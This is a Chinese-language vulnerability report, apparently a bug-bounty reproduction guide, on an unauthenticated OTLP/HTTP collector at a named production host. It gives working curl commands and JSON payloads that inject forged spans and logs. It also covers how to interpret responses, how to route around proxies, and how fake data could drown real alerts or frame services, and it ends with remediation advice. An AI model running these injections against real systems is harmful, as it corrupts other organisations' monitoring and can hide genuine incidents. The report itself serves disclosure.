# OTLP/HTTP collector 未鉴权写入（trace / log / metric 注入）

## 前置条件
- 目标域名解析到 Cloudflare（本例 104.18.18.168 / 104.18.19.168），源站为 Go 服务：`GET /health` → `404 page not found`（默认 http.ServeMux 的纯文本 404 即指纹）。
- 无需任何凭据：无 Cookie、无 Authorization、无 API key、无 mTLS、无来源 IP 限制。
- 端口 443 仅暴露 OTLP 语义路径 `/v1/traces`、`/v1/logs`、`/v1/metrics`（glot 风格 OTel Collector receiver）。

## 1. 最小探针（不产生数据）
```bash
TARGET=https://otel-http.toobit.com

# 空 JSON：collector 直接回 partialSuccess，证明请求被 receiver 接受
curl -sSk -m 20 -X POST -H 'Content-Type: application/json' \
  --data-binary '{}' "$TARGET/v1/traces" -w '\n[%{http_code}]\n'
# 期望： {"partialSuccess":{}}   [200]
```
> 对严格的 receiver，空 body 也可能返 400；此时用第 2 步的合法载荷判定，不要仅凭 400 判"有鉴权"。

## 2. 注入伪造 span（完整 OTLP/JSON 字段）
`otlp_span.json`：
```json
{
  "resourceSpans": [{
    "resource": {"attributes": [
      {"key": "service.name", "value": {"stringValue": "artex-authz-probe"}}
    ]},
    "scopeSpans": [{
      "scope": {"name": "artex"},
      "spans": [{
        "traceId": "0123456789abcdef0123456789abcdef",
        "spanId": "0123456789abcdef",
        "name": "artex-unauth-probe",
        "kind": 1,
        "startTimeUnixNano": "1762900000000000000",
        "endTimeUnixNano": "1762900000001000000"
      }]
    }]
  }]
}
```
```bash
curl -sSk -m 20 -X POST -H 'Content-Type: application/json' \
  --data-binary @otlp_span.json "$TARGET/v1/traces" -w '\n[%{http_code}]\n'
# 期望： {"partialSuccess":{}}   [200]
```
判据：**200 且响应中没有 `rejectedSpans` / `errorMessage`** ⇒ span 已被接收（partialSuccess 为空对象表示"零拒绝"）。
traceId 必须是 32 位 hex、spanId 16 位 hex，否则会被判 `invalid trace id` 计入 rejectedSpans —— 那是有校验、不是有鉴权。

## 3. 注入伪造日志
`otlp_log.json`：
```json
{
  "resourceLogs": [{
    "resource": {"attributes": [
      {"key": "service.name", "value": {"stringValue": "artex-authz-probe"}}
    ]},
    "scopeLogs": [{
      "scope": {"name": "probe"},
      "logRecords": [{
        "timeUnixNano": "1762900000000000000",
        "severityNumber": 9,
        "severityText": "INFO",
        "body": {"stringValue": "unauth-write-probe-<RANDOM>"}
      }]
    }]
  }]
}
```
```bash
curl -sSk -m 20 -X POST -H 'Content-Type: application/json' \
  --data-binary @otlp_log.json "$TARGET/v1/logs" -w '\n[%{http_code}]\n'
```
两种可接受结果：
- `200 {"partialSuccess":{}}` → 日志已入库；
- `503 {"code":14,"message":"data refused due to high memory usage"}` → **collector 内存限流拒绝，不是鉴权拒绝**。请求已经走到 receiver 的 processor/memory_limiter，说明鉴权层不存在，只是当前水位高。换个时间窗或只发 trace 再试。

## 4. 判据汇总
| 现象 | 结论 |
|---|---|
| `/v1/traces` 返回 200 `{"partialSuccess":{}}` 无 rejectedSpans | 未鉴权 + 写入成功 |
| 返回 401/403 + `authentication required` / `rpc error: code = Unauthenticated` | 有鉴权（OTLP receiver 的 auth extension 生效） |
| 返回 503 `data refused due to high memory usage` | 无鉴权，仅被内存限流挡住 |
| 返回 404 page not found | 路径不存在 / Host 打错（还没到 receiver） |
| 415 Unsupported Media Type | 少了 `Content-Type: application/json`（protobuf 端点则要 `application/x-protobuf`） |

## 失败时常见原因
1. **Host/解析打偏**：同域常有多个 Cloudflare 站点，用 `--resolve host:443:<CF_IP>` 固定，并先 `GET /health` 确认 404 纯文本而非 CF 错误页。
2. **本机代理改写**：本机有代理时务必 `--noproxy '*'`，否则流量被拉回别的节点或触发挑战。
3. **误把内存限流当鉴权**：503 + `code:14` 是 memory_limiter，重复几次或改发 trace 即可区分。
4. **traceId/spanId 长度错**：会被 rejectedSpans 拒绝，误判为"端点受限"。

## 影响面（定级依据）
- 污染链路追踪：伪造 service.name 可让告警/仪表盘出现幻觉服务与错误率；
- 污染日志检索：向 SIEM/日志平台灌任意 body，可用于淹没真实告警、栽赃服务；
- 作为日志投递通道：无需任何凭据即可向对方可观测性后端持续写数据（噪音/成本攻击面）。
- 不能直接读取数据，也不能 RCE；因此定 medium，而非 critical。

## 修复建议
OTLP receiver 前置认证（`basicauth`/`bearertokenauth`/`oauth2client` extension），或在 Cloudflare/网关层对 `/v1/*` 做 mTLS、IP allowlist、签名校验；对外只暴露 Collector 的 `otlphttp` exporter 侧而非 receiver。
